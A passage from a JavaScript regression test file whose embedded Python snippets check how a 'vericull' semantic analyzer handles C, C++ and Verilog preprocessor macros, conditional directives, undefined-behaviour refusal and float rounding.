v7_ob = BT + "define NET wire module kept_from_dir_macro; endmodule\\n" + BT + "default_nettype " + BT + "NET\\n"
r7_fn = SEM.analyze_semantic(v7_fn, [{"needle": "DISCARD_DIR_ARG", "must_be_absent": 0}], lang="verilog")
r7_ob = SEM.analyze_semantic(v7_ob, [{"needle": "kept_from_dir_macro", "must_be_absent": 0}], lang="verilog")
res["r24_m7_verilog_directive_macro_operand_expansion"] = (
    r7_fn["all_claims_satisfied"] is False
    and r7_ob["all_claims_satisfied"] is True
)

# M8: Multiline macro alias to function-like macro blanks discarded args!
v8_ml = BT + "define F(x) 0\\n" + BT + "define A \\\\\\n  " + BT + "F\\nmodule m; int x = " + BT + "A(ML_DISCARDED); endmodule\\n"
r8_ml = SEM.analyze_semantic(v8_ml, [{"needle": "ML_DISCARDED", "must_be_absent": 0}], lang="verilog")
res["r24_m8_verilog_multiline_alias_blanks_args"] = (
    r8_ml["all_claims_satisfied"] is False
    and r8_ml["claim_results"][0]["matched_by"] == "none"
)

# M9: Escaped identifier containing backtick + macro name does NOT expand macro!
v9_esc = BT + "define Z 1987\\nmodule m; wire \\\\foo" + BT + "Z = 1; endmodule\\n"
r9_esc = SEM.analyze_semantic(v9_esc, [{"needle": "1987", "must_be_absent": 0}], lang="verilog")
res["r24_m9_verilog_escaped_ident_no_macro_expand"] = (
    r9_esc["all_claims_satisfied"] is False
)

# M10: External macro invocation taints subsequent conditional state for positive claims!
v10_st = (
    BT + "define ON 1\\n" + BT + "EXT\\n"
    + BT + "ifdef ON\\nmodule after_ext_on; endmodule\\n" + BT + "endif\\n"
)
r10_st = SEM.analyze_semantic(v10_st, [{"needle": "after_ext_on", "must_be_absent": 0}], lang="verilog")
res["r24_m10_verilog_external_macro_taints_subsequent_state"] = (
    r10_st["all_claims_satisfied"] is False
    and r10_st["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
)

# M11: Unsupported SystemVerilog conditional expression ifdef (A || ON) refuses absence certification!
v11_sv = (
    BT + "undef A\\n" + BT + "define ON 1\\n"
    + BT + "ifdef (A || ON)\\nmodule sv_cond_mod; endmodule\\n" + BT + "endif\\n"
)
r11_sv = SEM.analyze_semantic(v11_sv, [{"needle": "sv_cond_mod", "must_be_absent": 1}], lang="verilog")
res["r24_m11_verilog_unsupported_sv_cond_refuses_absence"] = (
    r11_sv["all_claims_satisfied"] is False
    and r11_sv["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
)

# L2: Deterministically dead nested branch under uncertain ancestor does NOT poison ALWAYS!
vL2_dead = (
    BT + "undef NEVER\\n" + BT + "define ALWAYS 1\\n"
    + BT + "ifdef EXT_COND\\n" + BT + "ifdef NEVER\\n" + BT + "undef ALWAYS\\n" + BT + "endif\\n" + BT + "endif\\n"
    + BT + "ifdef ALWAYS\\nmodule always_kept; endmodule\\n" + BT + "endif\\n"
)
rL2_d = SEM.analyze_semantic(vL2_dead, [{"needle": "always_kept", "must_be_absent": 0}], lang="verilog")
res["r24_l2_verilog_dead_nested_branch_no_poison"] = (
    rL2_d["all_claims_satisfied"] is True
    and rL2_d["claim_results"][0]["matched_by"] == "literal_active"
)

print(json.dumps(res))
`));
  const expectedR24Keys = [
    "r24_m1_char_literal_in_claim",
    "r24_m2_pp_number_host_builtin_preserved",
    "r24_m3_splice_before_quote_escape",
    "r24_m4_builtin_column_preserved",
    "r24_m5_no_o0_o1_hybrid_constant_p_drift",
    "r24_l1_string_literal_no_diag_tag_hijack",
    "r24_m6_verilog_depth32_external_leaf_refuses_absence",
    "r24_m7_verilog_directive_macro_operand_expansion",
    "r24_m8_verilog_multiline_alias_blanks_args",
    "r24_m9_verilog_escaped_ident_no_macro_expand",
    "r24_m10_verilog_external_macro_taints_subsequent_state",
    "r24_m11_verilog_unsupported_sv_cond_refuses_absence",
    "r24_l2_verilog_dead_nested_branch_no_poison",
  ];
  for (const k of expectedR24Keys) {
    assert.equal(out[k], true, `R24 regression failed: ${k}`);
  }
});

test("Phase 18 Review R25 regression suite (R25-M1..M11, R25-L1 direct Clang AST & Verilog lattice)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: __has_feature(undefined_behavior_sanitizer) matches ordinary non-sanitizer compilation (0, NOT 1)!
s1_ub = "#if __has_feature(undefined_behavior_sanitizer)\\n#define LIM 1\\n#else\\n#define LIM 0\\n#endif\\nvoid note(int);\\n"
res["r25_m1_no_ubsan_feature_drift"] = (
    cm(s1_ub + "int ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s1_ub + "int ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M2: __builtin_object_size(p, 0) matches -O0 (-1, NOT -O1 20)!
s2_bos = "#define LIM ((int)__builtin_object_size(p, 0))\\nvoid note(int);\\n"
res["r25_m2_object_size_matches_o0"] = (
    cm(s2_bos + "int ok(int x){return x == -1;}\\nvoid f(int d){char b[20]; char *p = b; if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s2_bos + "int ok(int x){return x == 20;}\\nvoid f(int d){char b[20]; char *p = b; if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M3: static function opening line preserves exact __builtin_COLUMN() (35, NOT 57)!
s3_sc = "void note(int);\\nint ok(int x){return x == 35;}\\nstatic void f(int d) { enum { C = __builtin_COLUMN() }; if(!ok(d))return; note(d); }\\n"
s3_sc_bad = "void note(int);\\nint ok(int x){return x == 57;}\\nstatic void f(int d) { enum { C = __builtin_COLUMN() }; if(!ok(d))return; note(d); }\\n"
res["r25_m3_static_fn_column_preserved"] = (
    cm(s3_sc, "d == C")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s3_sc_bad, "d == C")["claim_results"][1]["matched_by"] == "none"
)

# M4: Redundant outer parentheses on char-literal claim (d == ('(' + 1)) credits 41!
s4_41 = "void note(int);\\nint ok(int x){return x == 41;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_42 = "void note(int);\\nint ok(int x){return x == 42;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r25_m4_outer_parens_char_literal"] = (
    cm(s4_41, "(d == ('(' + 1))")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s4_42, "(d == (')' + 1))")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M5: C++17 digit separator on LHS (1'000 == d) credits 1000!
s5_sep = "void note(int);\\nint ok(int x){return x == 1000;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r25_m5_cpp17_digit_separator_lhs"] = (
    cm(s5_sep, "1'000 == d", lang="cpp")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s5_sep, "d == 1'000", lang="cpp")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M6: C++17 raw string literal containing quote & // in claim credits sizeof == 6!
s6_raw = "void note(int);\\nint ok(int x){return x == 6;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r25_m6_cpp17_raw_string_in_claim"] = (
    cm(s6_raw, 'd == (int)sizeof(R"x(a"//b)x")', lang="cpp")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s6_raw, 'd == (int)sizeof("a\\\\"//b")', lang="cpp")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M7: Second macro USE after macro-valued default_nettype NET expands cleanly!
v7_m = BT + "define NET wire\\n" + BT + "define USE module tail_ok; endmodule\\n" + BT + "default_nettype " + BT + "NET " + BT + "USE\\n"
r7_m = SEM.analyze_semantic(v7_m, [{"needle": "tail_ok", "must_be_absent": 0}], lang="verilog")
res["r25_m7_verilog_second_macro_after_dir_operand"] = (
    r7_m["all_claims_satisfied"] is True
    and r7_m["claim_results"][0]["matched_by"] == "literal_active"
)

# M8: Literal text after macro-valued default_nettype NET retains its exact 4-byte original span!
v8_m = BT + "define NET wire\\n" + BT + "default_nettype " + BT + "NET module kept; endmodule\\n"
k_off = v8_m.encode("utf-8").index(b"kept")
r8_m = SEM.analyze_semantic(v8_m, [{"needle": "kept", "must_be_absent": 1, "span_start": k_off, "span_end": k_off + 4}], lang="verilog")
res["r25_m8_verilog_exact_span_after_macro_dir_operand"] = (
    r8_m["all_claims_satisfied"] is False
    and r8_m["claim_results"][0]["matched"] is True
    and r8_m["claim_results"][0]["offset"] == k_off
)

# M9: External invocation EXT inside unselected possibly-active ifdef FLAG arm taints subsequent ON state!
v9_m = (
    BT + "define ON 1\\n" + BT + "ifdef FLAG\\n" + BT + "EXT\\n" + BT + "endif\\n"
    + BT + "ifdef ON\\nmodule after_flag_ext; endmodule\\n" + BT + "endif\\n"
)
r9_m = SEM.analyze_semantic(v9_m, [{"needle": "after_flag_ext", "must_be_absent": 0}], lang="verilog")
res["r25_m9_verilog_ext_in_uncertain_arm_taints_state"] = (
    r9_m["all_claims_satisfied"] is False
    and r9_m["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
)

# M10: Function-like identity macro ID(x) forwarding external EXT in its actual argument taints subsequent ON state!
v10_m = (
    BT + "define ON 1\\n" + BT + "define ID(x) x\\n" + BT + "ID(" + BT + "EXT)\\n"
    + BT + "ifdef ON\\nmodule after_id_ext; endmodule\\n" + BT + "endif\\n"
)
r10_m = SEM.analyze_semantic(v10_m, [{"needle": "after_id_ext", "must_be_absent": 0}], lang="verilog")
res["r25_m10_verilog_fn_macro_arg_ext_taints_state"] = (
    r10_m["all_claims_satisfied"] is False
    and r10_m["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
)

# M11: Whitespace-free elsif(B || A) refuses absence certification!
v11_m = (
    BT + "undef A\\n" + BT + "define B 1\\n"
    + BT + "ifdef A\\nmodule m_a; endmodule\\n"
    + BT + "elsif(B || A)\\nmodule kept_wsfree; endmodule\\n"
    + BT + "endif\\n"
)
r11_m = SEM.analyze_semantic(v11_m, [{"needle": "kept_wsfree", "must_be_absent": 1}], lang="verilog")
res["r25_m11_verilog_wsfree_elsif_refuses_absence"] = (
    r11_m["all_claims_satisfied"] is False
    and r11_m["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
)

# L1: Unconditional elsif ALWAYS after uncertain ifdef EXT makes final else definitely dead (no poison of ON)!
vL1_m = (
    BT + "define ON 1\\n" + BT + "define ALWAYS 1\\n"
    + BT + "ifdef EXT_FIRST\\nmodule ext_m; endmodule\\n"
    + BT + "elsif ALWAYS\\nmodule alw_m; endmodule\\n"
    + BT + "else\\n" + BT + "undef ON\\n"
    + BT + "endif\\n"
    + BT + "ifdef ON\\nmodule on_still_kept; endmodule\\n" + BT + "endif\\n"
)
rL1_m = SEM.analyze_semantic(vL1_m, [{"needle": "on_still_kept", "must_be_absent": 0}], lang="verilog")
res["r25_l1_verilog_elsif_true_makes_else_dead"] = (
    rL1_m["all_claims_satisfied"] is True
    and rL1_m["claim_results"][0]["matched_by"] == "literal_active"
)

print(json.dumps(res))
`));
  const expectedR25Keys = [
    "r25_m1_no_ubsan_feature_drift",
    "r25_m2_object_size_matches_o0",
    "r25_m3_static_fn_column_preserved",
    "r25_m4_outer_parens_char_literal",
    "r25_m5_cpp17_digit_separator_lhs",
    "r25_m6_cpp17_raw_string_in_claim",
    "r25_m7_verilog_second_macro_after_dir_operand",
    "r25_m8_verilog_exact_span_after_macro_dir_operand",
    "r25_m9_verilog_ext_in_uncertain_arm_taints_state",
    "r25_m10_verilog_fn_macro_arg_ext_taints_state",
    "r25_m11_verilog_wsfree_elsif_refuses_absence",
    "r25_l1_verilog_elsif_true_makes_else_dead",
  ];
  for (const k of expectedR25Keys) {
    assert.equal(out[k], true, `R25 regression failed: ${k}`);
  }
});

test("Phase 18 Review R26 regression suite (R26-M1..M11, R26-L1 UB/objsize/decl-id/float32 & Verilog)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Frontend-folded integer overflow & C11 shift-sign-overflow refused (neither credited nor certified absent)
s1_1 = "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s1_0 = "void note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s1_pre = "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){\\nint bad = 2147483647 + 1;\\nif(!ok(d))return; note(d);}\\n"
res["r26_m1_frontend_folded_ub_refused"] = (
    cm(s1_1, "d == ((2147483647 + 1) < 0)")["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and cm(s1_0, "d == ((2147483647 + 1) < 0)")["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and cm(s1_1, "d == ((1 << 31) < 0)")["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and cm(s1_pre, "d == (bad < 0)")["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
)

# M2: Non-equivalent UBSan branch or UBSan-only compile error fails closed (NEVER falsely credits 1)
s2_swap = (
    "#if __has_feature(undefined_behavior_sanitizer)\\n#define EXP 0\\n#else\\n#define EXP ((a + 1) < 0)\\n#endif\\n"
    "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){int a = 2147483647; if(!ok(d))return; note(d);}\\n"
)
s2_err = (
    "#if __has_feature(undefined_behavior_sanitizer)\\n#error nope\\n#endif\\n"
    "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){int a = 2147483647; if(!ok(d))return; note(d);}\\n"
)
res["r26_m2_aux_ubsan_equiv_and_fail_closed"] = (
    cm(s2_swap, "d == EXP")["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and cm(s2_err, "d == ((a + 1) < 0)")["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
)

# M3: Dynamic objectsize on VLA fails closed (neither credits -1 nor certifies 5 absent)
s3_n1 = "void note(int);\\nint ok(int x){return x == -1;}\\nvoid f(int d){int n = 5; char b[n]; if(!ok(d))return; note(d);}\\n"
s3_5 = "void note(int);\\nint ok(int x){return x == 5;}\\nvoid f(int d){int n = 5; char b[n]; if(!ok(d))return; note(d);}\\n"
res["r26_m3_dynamic_objsize_vla_refused"] = (
    cm(s3_n1, "d == (int)__builtin_dynamic_object_size(b, 0)")["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and cm(s3_5, "d == (int)__builtin_dynamic_object_size(b, 0)")["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
)

# M4: Function-like macro VAL(1) with same-named enum VAL = 9 credits 1 and rejects 9
s4_1 = "#define VAL(x) (x)\\nenum { VAL = 9 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_9 = "#define VAL(x) (x)\\nenum { VAL = 9 };\\nvoid note(int);\\nint ok(int x){return x == 9;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r26_m4_func_macro_vs_enum_slice"] = (
    cm(s4_1, "d == VAL(1)")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s4_9, "d == VAL(1)")["claim_results"][1]["matched_by"] == "none"
)

# M5: Macro alias D -> d credits D == 1
s5 = "#define D d\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r26_m5_macro_var_alias_credits"] = (
    cm(s5, "D == 1")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M6: C++ ::d and ns::d preserve declaration identity (do NOT inherit param d guard)
s6 = "int d = 9;\\nnamespace ns { int d = 9; }\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r26_m6_cpp_decl_identity"] = (
    cm(s6, "::d == 1", lang="cpp")["claim_results"][1]["matched_by"] == "none"
    and cm(s6, "ns::d == 1", lang="cpp")["claim_results"][1]["matched_by"] == "none"
    and cm(s6, "d == 1", lang="cpp")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M7: Binary32 rounding: float d guarded at 16777216 credits 16777217, rejects 16777218; double rejects 16777217
s7_f = "void note(float);\\nint ok(float x){return x == 16777216;}\\nvoid f(float d){if(!ok(d))return; note(d);}\\n"
s7_d = "void note(double);\\nint ok(double x){return x == 16777216;}\\nvoid f(double d){if(!ok(d))return; note(d);}\\n"
res["r26_m7_binary32_rounding"] = (
    cm(s7_f, "d == 16777217")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s7_f, "d == 16777218")["claim_results"][1]["matched_by"] == "none"
    and cm(s7_d, "d == 16777217")["claim_results"][1]["matched_by"] == "none"
)

# M8: Verilog continued string inside 2-arg func macro forwarding external macro taints state
v8 = (
    BT + "define ON 1\\n" + BT + "define SND(a, b) b\\n"
    + BT + "SND(\\"line1 \\\\\\nline2\\", " + BT + "EXT)\\n"
    + BT + "ifdef ON\\nmodule m8; endmodule\\n" + BT + "endif\\n"
)
res["r26_m8_verilog_continued_str_arg"] = (
    SEM.analyze_semantic(v8, [{"needle": "m8", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched_by"]
    == "incomplete_preprocessing_refused"
)

# M9: Verilog directive operand inside possibly active uncertain ifdef arm taints state
v9 = (
    BT + "define ON 1\\n"
    + BT + "ifdef FLAG\\n" + BT + "default_nettype " + BT + "EXT\\n" + BT + "endif\\n"
    + BT + "ifdef ON\\nmodule m9; endmodule\\n" + BT + "endif\\n"
)
res["r26_m9_verilog_uncertain_dir_operand"] = (
    SEM.analyze_semantic(v9, [{"needle": "m9", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched_by"]
    == "incomplete_preprocessing_refused"
)

# M10: Verilog state-changing suffix after function-like directive operand taints state
v10 = (
    BT + "define ON 1\\n" + BT + "define ID(x) x\\n" + BT + "define KILL " + BT + "undef ON\\n"
    + BT + "default_nettype " + BT + "ID(wire) " + BT + "KILL\\n"
    + BT + "ifdef ON\\nmodule m10; endmodule\\n" + BT + "endif\\n"
)
res["r26_m10_verilog_dir_func_suffix"] = (
    SEM.analyze_semantic(v10, [{"needle": "m10", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched_by"]
    == "incomplete_preprocessing_refused"
)

# M11: Macro-generated directive remainder mapped to exact 4 bytes of invocation span
v11 = BT + "define NET wire module kept; endmodule\\n" + BT + "default_nettype " + BT + "NET\\n"
b11 = v11.encode("utf-8")
ns11 = b11.rindex((BT + "NET").encode("utf-8"))
r11 = SEM.analyze_semantic(v11, [{"needle": "kept", "must_be_absent": 1, "span_start": ns11, "span_end": ns11 + 4}], lang="verilog")["claim_results"][0]
res["r26_m11_verilog_dir_macro_span"] = (r11["passed"] is False and r11["matched_by"] == "literal_active")

# L1: Harmless local constant macro arg to empty macro does NOT poison unrelated later evidence
vl1 = (
    BT + "define ON 1\\n" + BT + "define SAFE 1\\n" + BT + "define EMPTY(x)\\n"
    + BT + "EMPTY(" + BT + "SAFE)\\n"
    + BT + "ifdef ON\\nmodule kept_l1; endmodule\\n" + BT + "endif\\n"
)
rl1 = SEM.analyze_semantic(vl1, [{"needle": "kept_l1", "must_be_absent": 0}], lang="verilog")["claim_results"][0]
res["r26_l1_verilog_harmless_safe_arg"] = (rl1["passed"] is True and rl1["matched_by"] == "literal_active")

print(json.dumps(res))
`));
  const expectedR26Keys = [
    "r26_m1_frontend_folded_ub_refused",
    "r26_m2_aux_ubsan_equiv_and_fail_closed",
    "r26_m3_dynamic_objsize_vla_refused",
    "r26_m4_func_macro_vs_enum_slice",
    "r26_m5_macro_var_alias_credits",
    "r26_m6_cpp_decl_identity",
    "r26_m7_binary32_rounding",
    "r26_m8_verilog_continued_str_arg",
    "r26_m9_verilog_uncertain_dir_operand",
    "r26_m10_verilog_dir_func_suffix",
    "r26_m11_verilog_dir_macro_span",
    "r26_l1_verilog_harmless_safe_arg",
  ];
  for (const k of expectedR26Keys) {
    assert.equal(out[k], true, `R26 regression failed: ${k}`);
  }
});

test("Phase 18 Review R27 regression suite (R27-M1..M7, R27-L1..L2 callee/pragma UB, callgraph, dom-call decl-id, float/int, Verilog)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Frontend-folded overflow inside reachable callee refused (both helper=1 and helper=0!)
s1_1 = "int ovf(void){ return (2147483647 + 1) < 0; }\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){int a = ovf(); if(!ok(d))return; note(d);}\\n"
s1_0 = "int ovf(void){ return (2147483647 + 1) < 0; }\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){int a = ovf(); if(!ok(d))return; note(d);}\\n"
r1_1 = cm(s1_1, "d == a")["claim_results"][1]
r1_0 = cm(s1_0, "d == a")["claim_results"][1]
res["r27_m1_callee_frontend_overflow_refused"] = (
    r1_1["passed"] is False and r1_1["matched_by"] == "incomplete_guard_probe_refused"
    and r1_0["passed"] is False and r1_0["matched_by"] == "incomplete_guard_probe_refused"
)

# M2: Source warning suppression (#pragma clang diagnostic ignored) does NOT bypass UB refusal
s2_p = (
    '#pragma clang diagnostic ignored "-Winteger-overflow"\\n'
    "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
)
r2_p = cm(s2_p, "d == ((2147483647 + 1) < 0)")["claim_results"][1]
res["r27_m2_pragma_suppressed_overflow_refused"] = (
    r2_p["passed"] is False and r2_p["matched_by"] == "incomplete_guard_probe_refused"
)

# M3: 35-function call chain to leaf signed overflow STILL refused (never silently drops UBSan past 32!)
chain = ["static int c0(void){ int a = 2147483647; return (a + 1) < 0; }"]
for i in range(1, 36):
    chain.append(f"static int c{i}(void){{ return c{i-1}(); }}")
s3_1 = "\\n".join(chain) + "\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){int v = c35(); if(!ok(d))return; note(d);}\\n"
s3_0 = "\\n".join(chain) + "\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){int v = c35(); if(!ok(d))return; note(d);}\\n"
r3_1 = cm(s3_1, "d == v")["claim_results"][1]
r3_0 = cm(s3_0, "d == v")["claim_results"][1]
res["r27_m3_deep_callgraph_ub_refused"] = (
    r3_1["passed"] is False and r3_1["matched_by"] == "incomplete_guard_probe_refused"
    and r3_0["passed"] is False and r3_0["matched_by"] == "incomplete_guard_probe_refused"
)

# M4: Ignored non-guarding ok(::d) AFTER (or before) note(d) does NOT grant declaration identity to ::d
s4 = (
    "int d = 9;\\nvoid note(int);\\nint ok(int x){return x == 1;}\\n"
    "void f(int d){ (void)ok(::d); if(!ok(d))return; note(d); (void)ok(::d); }\\n"
)
r4_g = cm(s4, "::d == 1", lang="cpp")["claim_results"][1]
r4_p = cm(s4, "d == 1", lang="cpp")["claim_results"][1]
res["r27_m4_non_guarding_call_no_decl_pollution"] = (
    r4_g["passed"] is True and r4_g["matched_by"] == "none"
    and r4_p["passed"] is False and r4_p["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M5: Helper-side float exact representable 16777218 AND double widening 0.1f BOTH prove & match!
s5_f = "void note(float);\\nint ok(float x){return x == 16777218;}\\nvoid f(float d){if(!ok(d))return; note(d);}\\n"
s5_d = "void note(double);\\nint ok(double x){return x == 0.1f;}\\nvoid f(double d){if(!ok(d))return; note(d);}\\n"
r5_f = cm(s5_f, "d == 16777218")["claim_results"][1]
r5_f_bad = cm(s5_f, "d == 16777216")["claim_results"][1]
r5_d = cm(s5_d, "d == 0.1f")["claim_results"][1]
r5_d_bad = cm(s5_d, "d == 0.1")["claim_results"][1]
res["r27_m5_helper_float_and_widening_exact"] = (
    r5_f["passed"] is False and r5_f["matched_by"] == "interprocedural_inlined_helper_guard"
    and r5_f_bad["passed"] is True and r5_f_bad["matched_by"] == "none"
    and r5_d["passed"] is False and r5_d["matched_by"] == "interprocedural_inlined_helper_guard"
    and r5_d_bad["passed"] is True and r5_d_bad["matched_by"] == "none"
)

# M6: Equivalent integer & double claim atoms match (int d guarded x==1 matches d==1.0, rejects d==2.0; lossy int32/float>=2^24 refused!)
s6_i = "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s6_big = "void note(int);\\nint ok(int x){return x == 16777216;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
r6_eq = cm(s6_i, "d == 1.0")["claim_results"][1]
r6_ne = cm(s6_i, "d == 2.0")["claim_results"][1]
r6_lossy = cm(s6_big, "d == 16777216.0f")["claim_results"][1]
res["r27_m6_int_float_claim_reconciled"] = (
    r6_eq["passed"] is False and r6_eq["matched_by"] == "interprocedural_inlined_helper_guard"
    and r6_ne["passed"] is True and r6_ne["matched_by"] == "none"
    and r6_lossy["passed"] is False and r6_lossy["matched_by"] == "incomplete_guard_probe_refused"
)

# M7: Verilog unselected possibly-active uncertain arm preserves continued-string state across newlines!
v7 = (
    BT + "define ON 1\\n"
    + BT + "ifdef FLAG\\n"
    + 'initial $display("line1 \\\\\\nline2"); ' + BT + "EXT\\n"
    + BT + "endif\\n"
    + BT + "ifdef ON\\nmodule m7_unc_str; endmodule\\n" + BT + "endif\\n"
)
r7 = SEM.analyze_semantic(v7, [{"needle": "m7_unc_str", "must_be_absent": 0}], lang="verilog")["claim_results"][0]
res["r27_m7_verilog_uncertain_arm_continued_string"] = (
    r7["passed"] is False and r7["matched_by"] == "incomplete_preprocessing_refused"
)

# L1: Uncalled function with VLA dynamic objectsize does NOT cause false refusal on unrelated probe
sl1 = (
    "int uncalled_vla(int n){ char b[n]; return (int)__builtin_dynamic_object_size(b, 0); }\\n"
    "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
)
rl1 = cm(sl1, "d == 1")["claim_results"][1]
res["r27_l1_uncalled_vla_no_false_refusal"] = (
    rl1["passed"] is False and rl1["matched_by"] == "interprocedural_inlined_helper_guard"
)

# L2: Uncalled externally visible function with signed add does NOT cause false UBSan refusal on probe
sl2 = (
    "int uncalled_add(int x){ return x + 1; }\\n"
    "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){int a = 0; if(!ok(d))return; note(d);}\\n"
)
rl2 = cm(sl2, "d == (a + 1)")["claim_results"][1]
res["r27_l2_uncalled_ubsan_no_false_refusal"] = (
    rl2["passed"] is False and rl2["matched_by"] == "interprocedural_inlined_helper_guard"
)

print(json.dumps(res))
`));
  const expectedR27Keys = [
    "r27_m1_callee_frontend_overflow_refused",
    "r27_m2_pragma_suppressed_overflow_refused",
    "r27_m3_deep_callgraph_ub_refused",
    "r27_m4_non_guarding_call_no_decl_pollution",
    "r27_m5_helper_float_and_widening_exact",
    "r27_m6_int_float_claim_reconciled",
    "r27_m7_verilog_uncertain_arm_continued_string",
    "r27_l1_uncalled_vla_no_false_refusal",
    "r27_l2_uncalled_ubsan_no_false_refusal",
  ];
  for (const k of expectedR27Keys) {
    assert.equal(out[k], true, `R27 regression failed: ${k}`);
  }
});

test("Phase 18 Review R28 regression suite (R28-M1..M7, R28-L1..L2 per-param decl-id, zero-double-round f32, int/frac, static/enum/fp/nosan UB, short-circuit, C++17 shift)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Unused second argument ok(d, ::d) does NOT grant declaration identity to ::d;
# AND multi-arg ok(x==1 && y==2) binds each atom to its SPECIFIC argument declaration!
s1_unused = (
    "int d = 9;\\nvoid note(int);\\nint ok(int x, int y){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d, ::d))return; note(d); }\\n"
)
s1_both = (
    "int d = 9;\\nvoid note(int);\\nint ok(int x, int y){ return x == 1 && y == 2; }\\n"
    "void f(int d){ if(!ok(d, ::d))return; note(d); }\\n"
)
r1_u_g = cm(s1_unused, "::d == 1", lang="cpp")["claim_results"][1]
r1_u_p = cm(s1_unused, "d == 1", lang="cpp")["claim_results"][1]
r1_b_g1 = cm(s1_both, "::d == 1", lang="cpp")["claim_results"][1]
r1_b_p2 = cm(s1_both, "d == 2", lang="cpp")["claim_results"][1]
r1_b_p1 = cm(s1_both, "d == 1", lang="cpp")["claim_results"][1]
res["r28_m1_per_param_decl_identity"] = (
    r1_u_g["passed"] is True and r1_u_g["matched_by"] == "none"
    and r1_u_p["passed"] is False and r1_u_p["matched_by"] == "interprocedural_inlined_helper_guard"
    and r1_b_g1["passed"] is True and r1_b_g1["matched_by"] == "none"
    and r1_b_p2["passed"] is True and r1_b_p2["matched_by"] == "none"
    and r1_b_p1["passed"] is False and r1_b_p1["matched_by"] == "interprocedural_inlined_helper_guard"
)

